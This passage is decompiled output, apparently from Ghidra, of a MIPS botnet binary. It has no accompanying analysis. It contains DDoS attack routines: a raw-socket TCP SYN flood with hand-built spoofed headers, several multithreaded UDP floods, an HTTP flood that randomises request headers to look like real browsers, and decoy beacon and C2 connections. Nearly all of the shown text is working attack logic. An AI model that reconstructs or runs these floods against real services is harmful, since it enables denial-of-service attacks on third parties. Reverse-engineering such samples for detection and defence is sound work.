      local_60 = CONCAT22(local_60._0_2_,uVar6);
      local_5c = 0;
      iVar4 = (*(code *)PTR_bind_00090048)(iVar2,&local_60,0x10);
      if (iVar4 < 0) {
        (*(code *)PTR_close_0008fecc)(iVar2);
      }
      else {
        local_40[0] = 0x400000;
        (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,local_38,4);
        (*(code *)PTR_fcntl_00090094)(iVar2,4,0x80);
        piVar8 = local_34 + iVar10;
        iVar10 = iVar10 + 1;
        *piVar8 = iVar2;
      }
    }
    iVar11 = iVar11 + -1;
  } while (iVar11 != 0);
  if (iVar10 != 0) {
    iVar11 = (*(code *)PTR_malloc_0008ffdc)(0x578);
    piVar8 = local_160;
    if (iVar11 == 0) {
      iVar11 = 0;
      do {
        iVar11 = iVar11 + 1;
        (*(code *)PTR_close_0008fecc)(*piVar8);
        piVar8 = piVar8 + 1;
      } while (iVar10 != iVar11);
    }
    else {
      rand_str(iVar11,0x578);
      local_38 = &local_60;
      while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar12 + extraout_v1)) {
        uVar3 = (uint)uVar1;
        if (uVar1 == 0) {
          uVar3 = rand_next();
          uVar3 = uVar3 % 0xfffe + 1 & 0xffff;
        }
        uVar5 = rand_next();
        iVar2 = 0;
        local_60 = uVar5 % 0xe0 + 0x20;
        piVar7 = piVar8;
        do {
          local_34 = (int *)*piVar7;
          local_30 = piVar7;
          local_2c = iVar2;
          (*(code *)PTR_setsockopt_0008ff44)(local_34,0,2,local_38,4);
          uVar6 = (*(code *)PTR_htons_0008ff00)(uVar3);
          local_50 = CONCAT22(local_50._0_2_,uVar6);
          (*(code *)PTR_sendto_00090010)(local_34,iVar11,0x578,0x4040,&local_50,0x10);
          iVar2 = local_2c + 1;
          piVar7 = local_30 + 1;
        } while (iVar10 != iVar2);
      }
      (*(code *)PTR_free_0008ffe4)(iVar11);
      iVar11 = 0;
      do {
        iVar11 = iVar11 + 1;
        (*(code *)PTR_close_0008fecc)(*piVar8);
        piVar8 = piVar8 + 1;
      } while (iVar10 != iVar11);
    }
  }
  return 0;
}

// ---- dispatch_h2_attack @ 0002097c ----

void dispatch_h2_attack(int param_1,int param_2,uint param_3,undefined4 param_4)

{
  bool bVar1;
  bool bVar2;
  int iVar3;
  undefined *puVar4;
  undefined *puVar5;
  int iVar6;
  undefined4 uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  undefined1 auStack_9f8 [256];
  undefined1 auStack_8f8 [512];
  undefined1 auStack_6f8 [64];
  int local_6b8;
  undefined4 local_6b4;
  int local_6b0;
  undefined4 local_6ac;
  uint local_6a8;
  longlong local_6a0;
  undefined4 local_698 [192];
  undefined4 local_398;
  undefined1 auStack_394 [508];
  undefined4 local_198;
  undefined1 auStack_194 [252];
  undefined1 auStack_98 [64];
  undefined1 auStack_58 [40];
  undefined *local_30;
  
  (*(code *)PTR_signal_0008fe94)(0xd,1);
  local_198 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_194,0,0xfc);
  local_398 = 0;
  (*(code *)PTR_memset_0008fea8)(auStack_394,0,0x1fc);
  iVar3 = (*(code *)PTR_strncmp_0008ff48)
                    (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2674,7);
  if (iVar3 == 0) {
    param_1 = param_1 + 7;
    bVar1 = true;
    bVar2 = false;
  }
  else {
    iVar3 = (*(code *)PTR_strncmp_0008ff48)
                      (param_1,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x266c,8);
    bVar1 = iVar3 == 0;
    if (bVar1) {
      param_1 = param_1 + 8;
    }
    bVar2 = true;
  }
  puVar4 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x2f);
  puVar5 = (undefined *)(*(code *)PTR_strchr_00090018)(param_1,0x3a);
  if (puVar5 == (undefined *)0x0) {
    if (puVar4 == (undefined *)0x0) {
      util_strcpy(&local_198,param_1);
      if (((param_2 == 0) && (param_2 = 0x50, bVar1)) && (bVar2)) {
        param_2 = 0x1bb;
      }
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
      iVar3 = param_2;
      goto LAB_00020b14;
    }
  }
  else if ((puVar4 == (undefined *)0x0) || (puVar5 < puVar4)) {
    iVar3 = (int)puVar5 - param_1;
    if (0xff < iVar3) {
      iVar3 = 0xff;
    }
    local_30 = puVar5;
    (*(code *)PTR_memcpy_0008ffd4)(&local_198,param_1,iVar3);
    puVar5 = local_30;
    auStack_194[iVar3 + -4] = 0;
    iVar3 = (*(code *)PTR_atoi_0008ff8c)(puVar5 + 1);
    if (((iVar3 < 1) && (iVar3 = param_2, param_2 == 0)) && (iVar3 = 0x1bb, !bVar2)) {
      iVar3 = 0x50;
    }
    if (puVar4 == (undefined *)0x0) {
      puVar4 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x1f98;
    }
    goto LAB_00020b14;
  }
  iVar3 = (int)puVar4 - param_1;
  if (0xff < iVar3) {
    iVar3 = 0xff;
  }
  (*(code *)PTR_memcpy_0008ffd4)(&local_198,param_1,iVar3);
  auStack_194[iVar3 + -4] = 0;
  iVar3 = param_2;
  if ((param_2 == 0) && (iVar3 = 0x1bb, !bVar2)) {
    iVar3 = 0x50;
  }
LAB_00020b14:
  util_strcpy(&local_398,puVar4);
  iVar6 = resolv_lookup_fast(&local_198);
  if (iVar6 != 0) {
    uVar7 = (*(code *)PTR_inet_ntoa_000900a8)(iVar6);
    util_strcpy(auStack_98,uVar7);
    util_strcpy(auStack_9f8,&local_198);
    util_strcpy(auStack_8f8,&local_398);
    util_strcpy(auStack_6f8,auStack_98);
    local_6b8 = iVar3;
    local_6b4 = param_4;
    local_6ac = util_strlen(&local_398);
    iVar3 = (*(code *)PTR_strchr_00090018)(&local_398,0x3f);
    local_6a8 = (uint)(iVar3 != 0);
    local_6a0 = (*(code *)PTR___time64_0008ff40)(0);
    local_6a0 = local_6a0 + (ulonglong)param_3;
    iVar3 = (*(code *)PTR_sysconf_0008fee8)(0x54);
    if (iVar3 < 0x41) {
      if (iVar3 < 1) {
        iVar3 = 1;
      }
    }
    else {
      iVar3 = 0x40;
    }
    iVar6 = iVar3 << 2;
    if (iVar6 < 0xc1) {
      if (iVar6 < 0x10) {
        iVar6 = 0x10;
      }
    }
    else {
      iVar6 = 0xc0;
    }
    local_6b0 = iVar3 * 0x18 + 0xc0;
    if (0x400 < local_6b0) {
      local_6b0 = 0x400;
    }
    (*(code *)PTR_pthread_attr_init_000900ac)(auStack_58);
    (*(code *)PTR_pthread_attr_setstacksize_000900b0)(auStack_58,0x30000);
    puVar8 = local_698;
    iVar3 = 0;
    puVar4 = PTR_LAB_0008feb0 + 0xe28;
    puVar9 = puVar8;
    do {
      iVar3 = iVar3 + 1;
      (*(code *)PTR_pthread_create_000900b4)(puVar9,auStack_58,puVar4,auStack_9f8);
      puVar9 = puVar9 + 1;
    } while (iVar6 != iVar3);
    (*(code *)PTR_pthread_attr_destroy_000900b8)(auStack_58);
    iVar3 = 0;
    do {
      iVar3 = iVar3 + 1;
      (*(code *)PTR_pthread_join_000900bc)(*puVar8,0);
      puVar8 = puVar8 + 1;
    } while (iVar6 != iVar3);
  }
  return;
}

// ---- nb_connect.constprop.0 @ 00021dbc ----

uint nb_connect_constprop_0(undefined4 param_1,undefined4 param_2)

{
  uint uVar1;
  int iVar2;
  undefined1 auStack_b8 [128];
  undefined2 local_38;
  undefined2 local_36;
  undefined4 local_34;
  undefined4 local_28;
  undefined4 local_24;
  undefined4 local_20;
  undefined4 local_1c;
  undefined4 local_18;
  int local_14;
  
  local_14 = 0;
  local_18 = 4;
  uVar1 = (*(code *)PTR_socket_0008fefc)(2,2,0);
  if (-1 < (int)uVar1) {
    (*(code *)PTR_fcntl_00090094)(uVar1,4,0x80);
    local_38 = 2;
    local_36 = (*(code *)PTR_htons_0008ff00)(param_2);
    local_34 = (*(code *)PTR_inet_addr_0009000c)(param_1);
    iVar2 = (*(code *)PTR_connect_0008ff04)(uVar1,&local_38,0x10);
    if (iVar2 == 0) {
      return uVar1;
    }
    iVar2 = (*(code *)PTR_memset_0008fea8)(auStack_b8,0,0x80);
    *(int *)(iVar2 + (uVar1 >> 5) * 4) = 1 << (uVar1 & 0x1f);
    local_24 = 0;
    local_28 = 0;
    local_20 = 0;
    local_1c = 800000;
    iVar2 = (*(code *)PTR___select_time64_00090058)(uVar1 + 1,0,iVar2,0,&local_28);
    if ((0 < iVar2) &&
       ((*(code *)PTR_getsockopt_000900a4)(uVar1,0xffff,0x1007,&local_14,&local_18), local_14 == 0))
    {
      return uVar1;
    }
    (*(code *)PTR_close_0008fecc)(uVar1);
  }
  return 0xffffffff;
}

// ---- fake_http_beacon.constprop.0 @ 00021f60 ----

void fake_http_beacon_constprop_0(undefined4 param_1,undefined4 param_2)

{
  int iVar1;
  int iVar2;
  undefined4 extraout_v1;
  undefined1 auStack_410 [1028];
  
  iVar1 = nb_connect_constprop_0(param_1,0x1bb);
  if (-1 < iVar1) {
    (*(code *)PTR___time64_0008ff40)(0);
    iVar2 = (*(code *)PTR_snprintf_0008feec)
                      (auStack_410,0x400,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2404,
                       param_2,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x22f0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x22f8,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14c0,extraout_v1);
    if (0 < iVar2) {
      (*(code *)PTR_send_00090038)(iVar1,auStack_410,iVar2,0x4000);
    }
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return;
}

// ---- fake_c2_frame.constprop.0 @ 0002212c ----

void fake_c2_frame_constprop_0(undefined4 param_1)

{
  int iVar1;
  undefined2 local_88;
  undefined1 local_86;
  undefined1 auStack_85 [125];
  
  iVar1 = nb_connect_constprop_0(param_1,0x20fb);
  if (-1 < iVar1) {
    local_88 = 0x25;
    local_86 = 0;
    (*(code *)PTR_memcpy_0008ffd4)
              (auStack_85,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x14b0,0x24);
    (*(code *)PTR_send_00090038)(iVar1,&local_88,0x27,0x4000);
    (*(code *)PTR_close_0008fecc)(iVar1);
  }
  return;
}

// ---- http_emit.constprop.0 @ 000221cc ----

undefined4 http_emit_constprop_0(int param_1,undefined4 param_2,int *param_3,undefined4 param_4)

{
  int iVar1;
  undefined4 uVar2;
  
  iVar1 = (*(code *)PTR_vsnprintf_000900f8)(param_1 + *param_3,0x800 - *param_3,param_4);
  uVar2 = 0xffffffff;
  if (-1 < iVar1) {
    uVar2 = 0xffffffff;
    if (iVar1 + *param_3 < 0x800) {
      *param_3 = iVar1 + *param_3;
      uVar2 = 0;
    }
  }
  return uVar2;
}

// ---- build_http_request.constprop.0 @ 0002224c ----
undefined4 build_http_request_constprop_0(undefined4 param_1)

{
  bool bVar1;
  bool bVar2;
  uint uVar3;
  uint uVar4;
  undefined4 uVar5;
  int iVar6;
  undefined4 uVar7;
  undefined *puVar8;
  undefined *puVar9;
  undefined *puVar10;
  undefined *puVar11;
  undefined4 extraout_v1;
  uint uVar12;
  undefined *puVar13;
  undefined4 uVar14;
  undefined *puVar15;
  undefined1 auStack_198 [192];
  undefined auStack_d8 [160];
  undefined4 local_38 [2];
  undefined *local_30;
  undefined4 local_2c;
  
  uVar3 = rand_next();
  uVar3 = uVar3 % 100;
  if (uVar3 < 0x32) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2250;
  }
  else if (uVar3 < 0x46) {
    bVar1 = true;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x224c;
  }
  else if (uVar3 < 0x50) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2244;
  }
  else if (uVar3 < 0x56) {
    bVar1 = false;
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x223c;
  }
  else {
    bVar1 = true;
    if (uVar3 < 0x5c) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2234;
    }
    else if (uVar3 < 0x60) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2230;
    }
    else {
      bVar1 = false;
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2228;
    }
  }
  uVar3 = rand_next();
  uVar3 = uVar3 % 10;
  if (uVar3 == 0) {
    local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2214;
  }
  else {
    local_30 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2220;
  }
  uVar4 = rand_next();
  puVar15 = *(undefined **)(PTR_PTR_0008ff24 + (uVar4 % 0xc) * 4 + -0x1d74);
  puVar9 = auStack_d8;
  uVar4 = rand_next();
  if (uVar4 % 100 < 0x2d) {
    uVar4 = rand_next();
    uVar4 = uVar4 % 0xe;
    puVar11 = PTR_PTR_0008ff24 + -0x1eb8;
LAB_000223d8:
    (*(code *)PTR_snprintf_0008feec)
              (puVar9,0xa0,PTR_DAT_0008ffd0 + -0x5494,*(undefined4 *)(puVar11 + uVar4 * 4));
  }
  else {
    if (uVar4 % 100 < 0x46) {
      uVar4 = rand_next();
      uVar4 = uVar4 & 7;
      puVar11 = PTR_PTR_0008ff24 + -0x1ed8;
      goto LAB_000223d8;
    }
    uVar14 = 0x3f;
    uVar4 = rand_next();
    uVar5 = *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 & 7) * 4 + -0x1ef8);
    uVar4 = rand_next();
    if ((uVar4 & 1) == 0) {
      uVar14 = 0x26;
    }
    uVar7 = rand_next();
    (*(code *)PTR_snprintf_0008feec)
              (puVar9,0xa0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2154,uVar5,uVar14,
               uVar7);
  }
  bVar2 = false;
  if (bVar1) {
    uVar4 = rand_next();
    if ((uVar4 & 1) == 0) {
      uVar4 = rand_next();
      uVar5 = rand_next();
      uVar12 = rand_next();
      bVar2 = false;
      puVar11 = (undefined *)
                (*(code *)PTR_snprintf_0008feec)
                          (auStack_198,0xc0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x211c,
                           uVar4 % 9999999,uVar5,uVar12 & 1);
    }
    else {
      local_2c = rand_next();
      uVar5 = rand_next();
      (*(code *)PTR___time64_0008ff40)(0);
      puVar11 = (undefined *)
                (*(code *)PTR_snprintf_0008feec)
                          (auStack_198,0xc0,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2140,
                           local_2c,uVar5,extraout_v1);
      bVar2 = bVar1;
    }
  }
  else {
    puVar11 = (undefined *)0x0;
  }
  local_38[0] = 0;
  puVar10 = local_30;
  iVar6 = http_emit_constprop_0
                    (param_1,0x800,local_38,PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20f0,
                     puVar13,puVar9,local_30);
  if (iVar6 == 0) {
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20e4,puVar15,puVar9,
                       puVar10);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar5 = *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 % 10) * 4 + -0x1d9c);
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20d8,uVar5,puVar9,puVar10)
    ;
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar4 = uVar4 % 100;
    if (uVar4 < 0x2d) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x20c4;
LAB_00022780:
      iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar13,uVar5);
    }
    else {
      if (uVar4 < 0x3c) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x204c;
        goto LAB_00022780;
      }
      if (0x4a < uVar4) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2010;
        goto LAB_00022780;
      }
      uVar4 = rand_next();
      if ((uVar4 & 1) == 0) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x386c;
      }
      else {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2208;
      }
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2020,puVar13);
    }
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2064,
                       *(undefined4 *)(PTR_PTR_0008ff24 + (uVar4 & 7) * 4 + -0x1dbc));
    puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90;
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    if (uVar3 == 0) {
      uVar4 = rand_next();
      if (uVar4 % 3 == 0) goto LAB_00022a50;
      puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3684;
    }
    else {
      uVar4 = rand_next();
      if (uVar4 % 0xf == 0) {
LAB_00022a50:
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x3598;
      }
      else {
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21f4;
      }
    }
    iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar13 + -0x1fc0,puVar8);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar4 = rand_next();
    uVar12 = 0x4b;
    if (uVar3 == 0) {
      uVar12 = 0x28;
    }
    if (uVar4 % 100 < uVar12) {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21e0;
    }
    else {
      puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21d4;
    }
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1fa8,puVar13);
    if (iVar6 != 0) {
      return 0xffffffff;
    }
    uVar3 = rand_next();
    if (uVar3 % 3 == 0) {
      uVar3 = rand_next();
      puVar13 = (undefined *)(uVar3 % 0xe10);
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f94,puVar13);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    uVar3 = rand_next();
    if (((uVar3 & 1) == 0) &&
       (iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f78,puVar13),
       iVar6 != 0)) {
      return 0xffffffff;
    }
    uVar3 = rand_next();
    uVar3 = uVar3 & 3;
    if (uVar3 == 0) {
      if (bVar1) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21cc;
      }
      else {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21b8;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21c4;
        }
      }
      puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f58;
LAB_00022b34:
      iVar6 = http_emit_constprop_0(param_1,0x800,local_38,puVar8,puVar13);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    else {
      if (uVar3 == 1) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21a4;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x21b0;
        }
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -8000;
        goto LAB_00022b34;
      }
      if (uVar3 == 2) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2190;
        }
        else {
          puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x219c;
        }
        puVar8 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f28;
        goto LAB_00022b34;
      }
    }
    if (bVar1) {
      uVar3 = rand_next();
      if ((uVar3 & 1) == 0) {
        iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ef8,puVar15);
        goto LAB_00022d24;
      }
    }
    else {
      uVar3 = rand_next();
      if ((uVar3 & 1) == 0) {
        uVar3 = rand_next();
        if ((uVar3 & 1) == 0) {
          puVar9 = PTR_DAT_0008ffd0 + -0x4814;
        }
        else {
          puVar9 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2184;
        }
        iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,
                           PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f10,puVar15,puVar9);
LAB_00022d24:
        puVar13 = puVar15;
        if (iVar6 != 0) {
          return 0xffffffff;
        }
      }
    }
    uVar3 = rand_next();
    if (uVar3 % 3 == 0) {
      puVar13 = (undefined *)rand_next();
      puVar9 = (undefined *)rand_next();
      puVar10 = (undefined *)rand_next();
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ee4,puVar13,puVar9,
                         puVar10);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    if (bVar1) {
      if (bVar2) {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + 0x41ac;
      }
      else {
        puVar13 = PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x2178;
      }
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1eb4,puVar13,puVar9,
                         puVar10);
      if (iVar6 != 0) goto LAB_000224d8;
      puVar13 = puVar11;
      iVar6 = http_emit_constprop_0
                        (param_1,0x800,local_38,
                         PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1ea0,puVar11,puVar9,
                         puVar10);
      if (iVar6 != 0) {
        return 0xffffffff;
      }
    }
    iVar6 = http_emit_constprop_0
                      (param_1,0x800,local_38,
                       PTR_s__v__121____Not_A_Brand__v__99__0008fe90 + -0x1f5c,puVar13,puVar9,
                       puVar10);
    uVar5 = 0xffffffff;
    if ((((iVar6 == 0) && (uVar5 = local_38[0], bVar1)) && (puVar11 != (undefined *)0x0)) &&
       (iVar6 = http_emit_constprop_0
                          (param_1,0x800,local_38,PTR_DAT_0008ffd0 + -0x5494,auStack_198,puVar9,
                           puVar10), uVar5 = local_38[0], iVar6 != 0)) {
      uVar5 = 0xffffffff;
    }
  }
  else {
LAB_000224d8:
    uVar5 = 0xffffffff;
  }
  return uVar5;
}

// ---- tcpflood_thread @ 000244d0 ----
undefined4 tcpflood_thread(undefined4 *param_1)

{
  ushort uVar1;
  int iVar2;
  undefined4 uVar3;
  uint uVar4;
  uint uVar5;
  undefined2 uVar6;
  int extraout_v1;
  uint extraout_v1_00;
  int iVar7;
  undefined4 uVar8;
  undefined1 local_70 [2];
  undefined2 local_6e;
  undefined2 local_6c;
  undefined2 local_6a;
  undefined2 local_68;
  undefined2 local_66;
  undefined4 local_64;
  undefined4 local_60;
  undefined2 local_5c;
  undefined2 local_5a;
  undefined4 local_58;
  undefined4 local_54;
  ushort local_50;
  undefined2 local_4e;
  undefined2 local_4c;
  undefined4 local_48;
  undefined4 local_44;
  undefined4 local_40;
  undefined4 local_3c;
  undefined4 local_38;
  undefined4 local_34;
  code *local_30;
  undefined2 *local_2c;
  
  uVar8 = *param_1;
  uVar1 = *(ushort *)(param_1 + 1);
  (*(code *)PTR___time64_0008ff40)(0);
  iVar7 = param_1[2];
  iVar2 = (*(code *)PTR_socket_0008fefc)(2,3,0xff);
  if (-1 < iVar2) {
    local_34 = 1;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0,3,&local_34,4);
    local_38 = 0x400000;
    (*(code *)PTR_setsockopt_0008ff44)(iVar2,0xffff,0x1001,&local_38,4);
    uVar3 = get_local_ip();
    (*(code *)PTR_memset_0008fea8)(local_70,0,0x28);
    local_70[0] = 0x45;
    local_6e = (*(code *)PTR_htons_0008ff00)(0x28);
    local_68 = 0x4006;
    local_50 = local_50 & 0xfc0 | 0x5002;
    local_48 = 0x20000;
    local_30 = (code *)PTR_checksum_generic_000900fc;
    local_2c = &local_5c;
    local_6a = 0;
    local_40 = 0;
    local_3c = 0;
    local_64 = uVar3;
    local_60 = uVar8;
    local_44 = uVar8;
    while ((*(code *)PTR___time64_0008ff40)(0), extraout_v1_00 < (uint)(iVar7 + extraout_v1)) {
      uVar4 = (uint)uVar1;
      if (uVar1 == 0) {
        uVar4 = rand_next();
        uVar4 = uVar4 % 0xfffe + 1 & 0xffff;
      }
      uVar5 = rand_next();
      uVar6 = rand_next();
      local_6c = (*(code *)PTR_htons_0008ff00)(uVar6);
      local_66 = 0;
      local_66 = (*local_30)(local_70,0x14);
      local_5c = (*(code *)PTR_htons_0008ff00)(uVar5 % 0xfbff + 0x400 & 0xffff);
      local_5a = (*(code *)PTR_htons_0008ff00)(uVar4);
      uVar8 = rand_next();
      local_58 = (*(code *)PTR_htonl_00090100)(uVar8);
      local_54 = 0;
      uVar5 = rand_next();
      local_4e = (*(code *)PTR_htons_0008ff00)(uVar5 % 0xf7ff + 0x800 & 0xffff);
      local_4c = 0;
      uVar8 = (*(code *)PTR_htons_0008ff00)(0x14);
      local_4c = checksum_tcpudp(local_70,local_2c,uVar8,0x14);
      uVar6 = (*(code *)PTR_htons_0008ff00)(uVar4);
      local_48 = CONCAT22(local_48._0_2_,uVar6);
      (*(code *)PTR_sendto_00090010)(iVar2,local_70,0x28,0x40,&local_48,0x10);
    }
    (*(code *)PTR_close_0008fecc)(iVar2);
  }
  return 0;
}

// ---- attack_udpflood @ 000250b4 ----

void attack_udpflood(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + -0x774;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_udpplain @ 000251b8 ----

void attack_udpplain(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_b0 [32];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 0x21) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 0x20;
  }
  puVar2 = local_b0;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x4190;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
    puVar2 = puVar2 + 1;
  } while (lVar1 != iVar3);
  return;
}

// ---- attack_udpbypass @ 000252bc ----

void attack_udpbypass(undefined4 param_1,undefined2 param_2,undefined4 param_3)

{
  long lVar1;
  undefined4 *puVar2;
  int iVar3;
  undefined4 *puVar4;
  undefined *puVar5;
  undefined4 local_50 [8];
  undefined4 local_30;
  undefined2 local_2c;
  undefined4 local_28;
  
  lVar1 = sysconf(0x54);
  if (lVar1 < 9) {
    if (lVar1 < 1) {
      lVar1 = 1;
    }
  }
  else {
    lVar1 = 8;
  }
  puVar2 = local_50;
  iVar3 = 0;
  puVar5 = PTR_LAB_0008feb0 + 0x3454;
  puVar4 = puVar2;
  local_30 = param_1;
  local_2c = param_2;
  local_28 = param_3;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_create_000900b4)(puVar4,0,puVar5,&local_30);
    puVar4 = puVar4 + 1;
  } while (lVar1 != iVar3);
  iVar3 = 0;
  do {
    iVar3 = iVar3 + 1;
    (*(code *)PTR_pthread_join_000900bc)(*puVar2,0);
